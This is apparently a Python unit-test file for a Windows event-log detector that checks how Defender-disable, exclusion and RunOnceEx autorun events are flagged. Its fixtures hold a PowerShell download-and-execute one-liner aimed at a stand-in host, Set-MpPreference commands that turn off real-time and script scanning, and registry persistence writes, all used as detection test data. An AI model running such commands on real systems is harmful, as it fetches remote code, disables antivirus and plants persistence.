"""Passive XML regression tests for security-state notifications and autorun writes."""

import unittest
from xml.etree import ElementTree as ET

from oxmole.detection import Observation
from oxmole.event import normalize
from oxmole.windows_control_context import refine_windows_control, windows_control_fact


DEFENDER = "Microsoft-Windows-Windows Defender"
SYSMON = "Microsoft-Windows-Sysmon"
HOST = "ws.example.test"
PATH = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring"
DEPEND = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\42\Depend\1"
RUN = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce\test"
GUIDS = [f"{{12223abc-1111-1111-1111-{n:012x}}}" for n in range(7)]


def xml(ident, eid, sec, *, host=HOST, provider=DEFENDER, channel=None, record=None, **fields):
    root = ET.Element("Event")
    system = ET.SubElement(root, "System")
    ET.SubElement(system, "Provider", Name=provider)
    for key, value in (("Computer", host), ("EventID", str(eid)), ("Channel", channel or provider + "/Operational"),
                       ("EventRecordID", str(10000 + sec) if record is None else record)):
        ET.SubElement(system, key).text = value
    ET.SubElement(system, "TimeCreated", SystemTime=str(1650000000 + sec))
    data = ET.SubElement(root, "EventData")
    for key, value in fields.items():
        ET.SubElement(data, "Data", Name=key).text = value
    event = normalize({"_source_path": "data/test/events.xml", "raw_text": ET.tostring(root, encoding="unicode")})
    row = Observation(ident, event.timestamp, event.source, event.host, event.event_id,
                      (event.image, event.target), (), (), [])
    return row, windows_control_fact(event, True)


def settings(*, old=None, new=None, **kwargs):
    return xml("change", 5007, 2, **kwargs, **{"Old Value": old or PATH + " = 0x0",
                                                "New Value": new or PATH + " = 0x1"})


def refine(*entries):
    refine_windows_control([(row, fact) for row, fact in entries if fact], True)
    return {row.ident: row for row, _ in entries}


def process(ident, sec, actor, parent, image, parent_image, command, session=6):
    return xml(ident, 1, sec, provider=SYSMON, ProcessGuid=GUIDS[actor], ParentProcessGuid=GUIDS[parent],
               Image=image, ParentImage=parent_image, LogonGuid=GUIDS[session], CommandLine=command)


def registry(ident, sec, actor, target, data, operation="SetValue"):
    return xml(ident, 13, sec, provider=SYSMON, ProcessGuid=GUIDS[actor],
               TargetObject=target, Details=data, EventType=operation)


class DefenderStateTests(unittest.TestCase):
    def test_measured_disable_follows_explicit_matching_setting(self):
        for previous in (PATH, r"Default\Real-Time Protection\DisableRealtimeMonitoring"):
            rows = refine(xml("off", 5001, 3), settings(old=previous + " = 0x00"))
            for ident in ("off", "change"):
                self.assertEqual(rows[ident].corroborated_signals[0][0], "TA0112")

    def test_single_state_and_repeated_states_have_no_independent_witness(self):
        rows = refine(xml("first", 5001, 2), xml("copy", 5001, 2), xml("second", 5001, 4))
        for row in rows.values():
            self.assertFalse(row.corroborated_signals)
            self.assertFalse(row.witnesses)
        nominated = [r for r in rows.values() if r.review_signals]
        self.assertEqual(len(nominated), 2)
        self.assertEqual({r.review_role for r in nominated}, {"defender-state-review"})
        self.assertEqual(len({r.review_group for r in nominated}), 1)

    def test_source_and_native_identity(self):
        for entry in (
            xml("bad", 5001, 1, provider="Other", channel=DEFENDER + "/Operational", Provider=DEFENDER),
            xml("bad", 5001, 1, channel="Application", Channel=DEFENDER + "/Operational"),
            xml("bad", 5007, 1, EventID="5001"), xml("bad", 5001, 1, record="0"),
            xml("bad", 5001, 1, host=""), xml("bad", 5001, 1, record="x"),
        ):
            self.assertIsNone(entry[1])
        for src in (settings(host="ws.another.test"), settings(record="10003")):
            self.assertFalse(refine(xml("off", 5001, 3), src)["off"].corroborated_signals)

    def test_only_correct_value_direction_and_target(self):
        for entry in (
            settings(new=PATH + " = 0x0"), settings(old=PATH + " = 0x1"), settings(new=PATH + " = 0x10"),
            settings(new=PATH.replace("DisableRealtimeMonitoring", "DisableArchiveScanning") + " = 0x1"),
            settings(new=PATH.replace("SOFTWARE", r"SOFTWARE\Policies") + " = 0x1"),
            settings(old="unknown"), xml("bad", 5004, 1), xml("bad", 5008, 1),
        ):
            self.assertIsNone(entry[1])

    def test_recovery_shutdown_installation_and_blocked_change_suppress(self):
        for context in (
            xml("ctx", 5000, 4), xml("ctx", 5013, 4),
            xml("ctx", 12, 1, provider="Microsoft-Windows-Kernel-General", channel="System"),
            xml("ctx", 6006, 4, provider="EventLog", channel="System"),
            xml("ctx", 7045, 1, provider="Service Control Manager", channel="System", ServiceName="WinDefend"),
            xml("ctx", 5007, 4, **{"Old Value": PATH + " = 1", "New Value": PATH + " = 0"}),
        ):
            rows = refine(xml("off", 5001, 3), settings(), context)
            self.assertFalse(rows["off"].corroborated_signals)
            self.assertFalse(rows["off"].review_signals)
            self.assertFalse(rows["change"].corroborated_signals)

    def test_direct_observed_request_and_off_but_no_quoted_example(self):
        base = "powershell.exe -NoProfile -Command "
        disable = "Set-MpPreference -DisableRealtimeMonitoring $true"
        for command, elevated in ((base + disable, True), (base + "'"+ disable + "'", False),
                                  (base + "Write-Output '" + disable + "'", False),
                                  (base + disable.replace("$true", "$false"), False)):
            entry = process("start", 1, 2, 3, "powershell.exe", "cmd.exe", command)
            rows = refine(entry, xml("off", 5001, 3))
            self.assertEqual(bool(rows["off"].corroborated_signals), elevated)


class RunOnceExTests(unittest.TestCase):
    def case(self, *, parent=4, session=6, lag=5, target=DEPEND, payload=r"D:\cache\client.dll",
             anchor_data='powershell.exe "iex ((New-Object Net.WebClient).DownloadString(\'https://example.test/x\'))"',
             operation="SetValue", anchor_parent="powershell.exe"):
        return refine(
            process("wrapper", 1, 1, 4, "cmd.exe", "powershell.exe", "cmd /c reg add " + DEPEND),
            process("writer", 2, 2, 1, "reg.exe", "cmd.exe", "reg add " + DEPEND, session),
            registry("write", 3, 2, target, payload, operation),
            process("anchor-start", 4, 3, parent, "powershell.exe", anchor_parent, "powershell " + RUN),
            registry("anchor", lag, 3, RUN, anchor_data),
        )

    def test_exact_shared_origin_separate_writers(self):
        rows = self.case()
        self.assertEqual(rows["write"].corroborated_signals[0][0], "TA0003")
        self.assertFalse(rows["writer"].corroborated_signals)
        self.assertFalse(rows["wrapper"].corroborated_signals)

    def test_unrelated_installers_deletions_and_clock(self):
        for params in ({"parent": 5}, {"session": 5}, {"lag": 90}, {"payload": r"C:\Program Files\Vendor\a.dll"},
                       {"anchor_data": "powershell.exe C:\\setup\\postinstall.ps1"},
                       {"target": RUN}, {"operation": "DeleteValue"}, {"anchor_parent": "explorer.exe"},
                       {"payload": r"C:\setup\postinstall.cmd"}):
            self.assertFalse(self.case(**params)["write"].corroborated_signals, params)


class ConfigurationEffectTests(unittest.TestCase):
    path = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions"
    script = PATH.replace("DisableRealtimeMonitoring", "DisableScriptScanning")

    def change(self, ident, sec, *, before="", after="", **overrides):
        return xml(ident, 5007, sec, **overrides, **{"Old Value": before, "New Value": after})

    def test_added_exclusions_are_reviewable_changes_and_not_tactic_evidence(self):
        entries = [
            self.change("file", 1, after=self.path + r"\Paths\C:\Program Files\Example\cache = 0x0000"),
            self.change("process", 2, after=self.path + r"\Processes\database.exe = 0"),
            self.change("extension", 3, after=self.path + r"\Extensions\.obj = 0x0"),
        ]
        rows = refine(*entries)
        self.assertEqual(len({r.review_group for r in rows.values()}), 1)
        for row in rows.values():
            self.assertTrue(row.review_signals)
            self.assertFalse(row.witnesses)
            self.assertFalse(row.corroborated_signals)
        self.assertIn("files opened by process", rows["process"].review_activity[1])

    def test_replayed_changed_missing_and_removed_exclusions(self):
        old_item = self.path + r"\Processes\old.exe"
        item = self.path + r"\Processes\new.exe"
        tests = [
            (self.change("change", 3, before=old_item+" = 0", after=item+" = 0"), True),
            (self.change("change", 3, before=item+" = 0", after=item+" = 0"), False),
            (self.change("change", 3, before=item+" = 1", after=item+" = 0"), False),
            (self.change("change", 3, before="[unknown]", after=item+" = 0"), False),
            (self.change("change", 3, before=item+" = 0"), False),
            (self.change("change", 3, after=item+" = 1"), False),
            (self.change("change", 3, after=item+" = 0", provider="Different"), False),
            (self.change("change", 3, after=item+" = 0", channel="Application"), False),
            (xml("change", 5007, 3, **{"New Value": item+" = 0"}), False),
        ]
        for entry, send in tests:
            row = refine(entry)["change"]
            self.assertEqual(bool(row.review_signals), send)
            self.assertFalse(row.corroborated_signals)

    def test_broad_scope_maintenance_and_quick_rollback(self):
        root = self.path + r"\Paths\%SystemDrive%" + "\\ = 0"
        entry = lambda: self.change("change", 3, after=root)
        self.assertEqual(refine(entry())["change"].corroborated_signals[0][0], "TA0112")
        for context in (self.change("undo", 5, before=root),
                        xml("maint", 6005, 2, provider="EventLog", channel="System"),
                        xml("blocked", 5013, 3)):
            row = refine(entry(), context)["change"]
            self.assertFalse(row.corroborated_signals)
            self.assertFalse(row.review_signals)
        row = refine(entry(), self.change("other", 5, before=self.path+r"\Processes\db.exe = 0"))["change"]
        self.assertTrue(row.corroborated_signals)

    def test_explicit_script_toggle_recovery_duplicate_and_independent_request(self):
        off = lambda: self.change("off", 3, before=self.script+" = 0", after=self.script+" = 1")
        on = self.change("on", 5, before=self.script+" = 1", after=self.script+" = 0")
        repeat = self.change("repeat", 4, before=self.script+" = 0", after=self.script+" = 1")
        actor = process("cmd", 2, 2, 3, "pwsh.exe", "cmd.exe", "pwsh -c Set-MpPreference -DisableScriptScanning $true")
        for row in refine(off(), repeat).values():
            self.assertTrue(row.review_signals)
            self.assertFalse(row.corroborated_signals)
        for row in refine(off(), on, actor).values():
            self.assertFalse(row.corroborated_signals)
        self.assertTrue(refine(off(), actor)["off"].corroborated_signals)
        self.assertFalse(refine(off(), xml("state", 5001, 5))["off"].corroborated_signals)


if __name__ == "__main__":
    unittest.main()
